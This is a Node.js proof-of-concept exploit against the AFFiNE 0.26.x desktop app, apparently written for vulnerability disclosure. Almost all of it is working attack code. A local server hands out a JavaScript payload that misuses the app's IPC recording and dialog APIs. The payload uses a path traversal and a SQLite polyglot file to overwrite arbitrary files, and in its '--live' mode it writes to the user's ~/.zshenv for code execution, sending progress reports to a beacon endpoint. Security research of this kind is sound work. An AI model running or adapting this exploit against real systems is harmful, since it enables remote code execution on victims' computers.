// AFFiNE 0.26.x PoC. Default mode writes a test file under /tmp.

const http = require('http');
const fs = require('fs');
const path = require('path');
const { execFileSync } = require('child_process');

const LIVE = process.argv.includes('--live');
const PORT = 3333;
const POLYGLOT_PATH = path.join(__dirname, 'affine-exploit.db');

if (!fs.existsSync(POLYGLOT_PATH)) {
  console.log('Building SQLite polyglot...');
  try {
    execFileSync('python3', [path.join(__dirname, 'build-polyglot.py')], { stdio: 'inherit' });
  } catch {
    console.error('\n  Failed to build polyglot. Run: python3 build-polyglot.py\n');
    process.exit(1);
  }
}

const POLYGLOT = fs.readFileSync(POLYGLOT_PATH);
const POLYGLOT_B64 = POLYGLOT.toString('base64');

const PAYLOAD_JS = `
(async function exploit() {
  const LIVE = ${LIVE};

  function log(m) { new Image().src = 'http://localhost:${PORT}/beacon?m=' + encodeURIComponent(m); }

  log('PAYLOAD_STARTED');

  let n = 0;
  while (!window.__apis && n++ < 200) await new Promise(r => setTimeout(r, 50));
  if (!window.__apis) { log('NO_IPC'); return; }
  log('IPC_READY');

  let home = '';
  try {
    const logPath = await window.__apis.debug.logFilePath();
    if (logPath && logPath.includes('/Users/'))
      home = '/Users/' + logPath.slice(logPath.indexOf('/Users/') + 7).split('/')[0];
    else if (logPath && logPath.includes('/home/'))
      home = '/home/' + logPath.slice(logPath.indexOf('/home/') + 6).split('/')[0];
  } catch {}
  if (LIVE && !home) { log('NO_HOME'); return; }

  const target = LIVE ? home + '/.zshenv' : '/tmp/affine-rce-test.db';
  log('TARGET:' + target);

  const polyglot = Uint8Array.from(atob('${POLYGLOT_B64}'), c => c.charCodeAt(0));
  try { await window.__apis.recording.setupRecordingFeature(); } catch {}

  const traversal = '../../../../../../../../../../tmp/afpoly';
  let rec;
  try {
    rec = await window.__apis.recording.startRecording({
      processGroupId: 99999,
      bundleIdentifier: traversal,
      name: 'x',
      apps: [],
      isRunning: true,
    });
    log('REC:' + rec.id);
  } catch (e) { log('ERR_REC:' + e.message); return; }

  if (!rec || rec.status !== 'recording') { log('BAD_STATE'); return; }
  await new Promise(r => setTimeout(r, 300));

  let rawPath;
  try {
    rawPath = (await window.__apis.recording.getRecording(rec.id))?.filepath;
  } catch (e) { log('ERR_GET:' + e.message); return; }
  if (!rawPath) { log('NO_PATH'); return; }

  const opusPath = rawPath.replace('.raw', '.opus');
  try { await window.__apis.recording.stopRecording(rec.id); } catch {}
  await new Promise(r => setTimeout(r, 500));

  try {
    await window.__apis.recording.readyRecording(rec.id, polyglot);
    log('WRITTEN:' + opusPath);
  } catch (e) { log('ERR_WRITE:' + e.message); return; }
  await new Promise(r => setTimeout(r, 500));

  let wsId;
  try {
    const res = await window.__apis.dialog.loadDBFile(opusPath);
    if (res?.error) { log('ERR_LOAD:' + res.error); return; }
    wsId = res?.workspaceId;
    log('WS:' + wsId);
  } catch (e) { log('ERR_LOAD:' + e.message); return; }
  if (!wsId) { log('NO_WS'); return; }

  const uid = '@peer(local);@type(workspace);@id(' + wsId + ');';
  try {
    await window.__apis.dialog.setFakeDialogResult({ filePath: target, canceled: false });
  } catch (e) { log('ERR_DIALOG:' + e.message); return; }

  try {
    const res = await window.__apis.dialog.saveDBFileAs(uid, 'backup');
    if (res?.error) { log('ERR_SAVE:' + res.error); return; }
    log('RCE_DONE:' + target);
  } catch (e) { log('ERR_SAVE:' + e.message); return; }

  log('DONE');
})();
`;

let locked = false;

const CORS_HEADERS = {
  'Access-Control-Allow-Origin': '*',
  'Access-Control-Allow-Methods': 'GET, OPTIONS',
};

http.createServer((req, res) => {
  const url = new URL(req.url, 'http://localhost');

  if (req.method === 'OPTIONS') {
    res.writeHead(204, CORS_HEADERS);
    return res.end();
  }

  if (url.pathname === '/beacon') {
    const msg = url.searchParams.get('m') || '';
    console.log('  ' + msg);
    res.writeHead(200, { 'Content-Type': 'text/plain', ...CORS_HEADERS });
    return res.end('ok');
  }

  if (url.pathname === '/lock') {
    const got = !locked;
    if (got) { locked = true; console.log('  [*] Lock acquired'); }
    res.writeHead(200, { 'Content-Type': 'text/plain', ...CORS_HEADERS });
    return res.end(got ? 'acquired' : 'busy');
  }

  if (url.pathname === '/payload.js') {
    if (locked) {
      res.writeHead(200, { 'Content-Type': 'application/javascript', ...CORS_HEADERS });
      return res.end('/* lock held */');
    }
    locked = true;
    console.log('  [+] Serving payload (lock acquired)');
    res.writeHead(200, { 'Content-Type': 'application/javascript', ...CORS_HEADERS });
    return res.end(PAYLOAD_JS);
  }

  locked = false;
  res.writeHead(200, { 'Content-Type': 'text/plain', ...CORS_HEADERS });
  res.end('ok');

}).listen(PORT, () => {
  console.log('\nAFFiNE 0.26.x PoC');
  console.log('  http://localhost:' + PORT);
  console.log('  Mode: ' + (LIVE ? 'LIVE (writes ~/.zshenv)' : 'SAFE (writes /tmp/)'));
  console.log('  Polyglot: ' + POLYGLOT.length + ' bytes');
  console.log('\n  Open a test workspace and run inject.js in DevTools.\n');
});

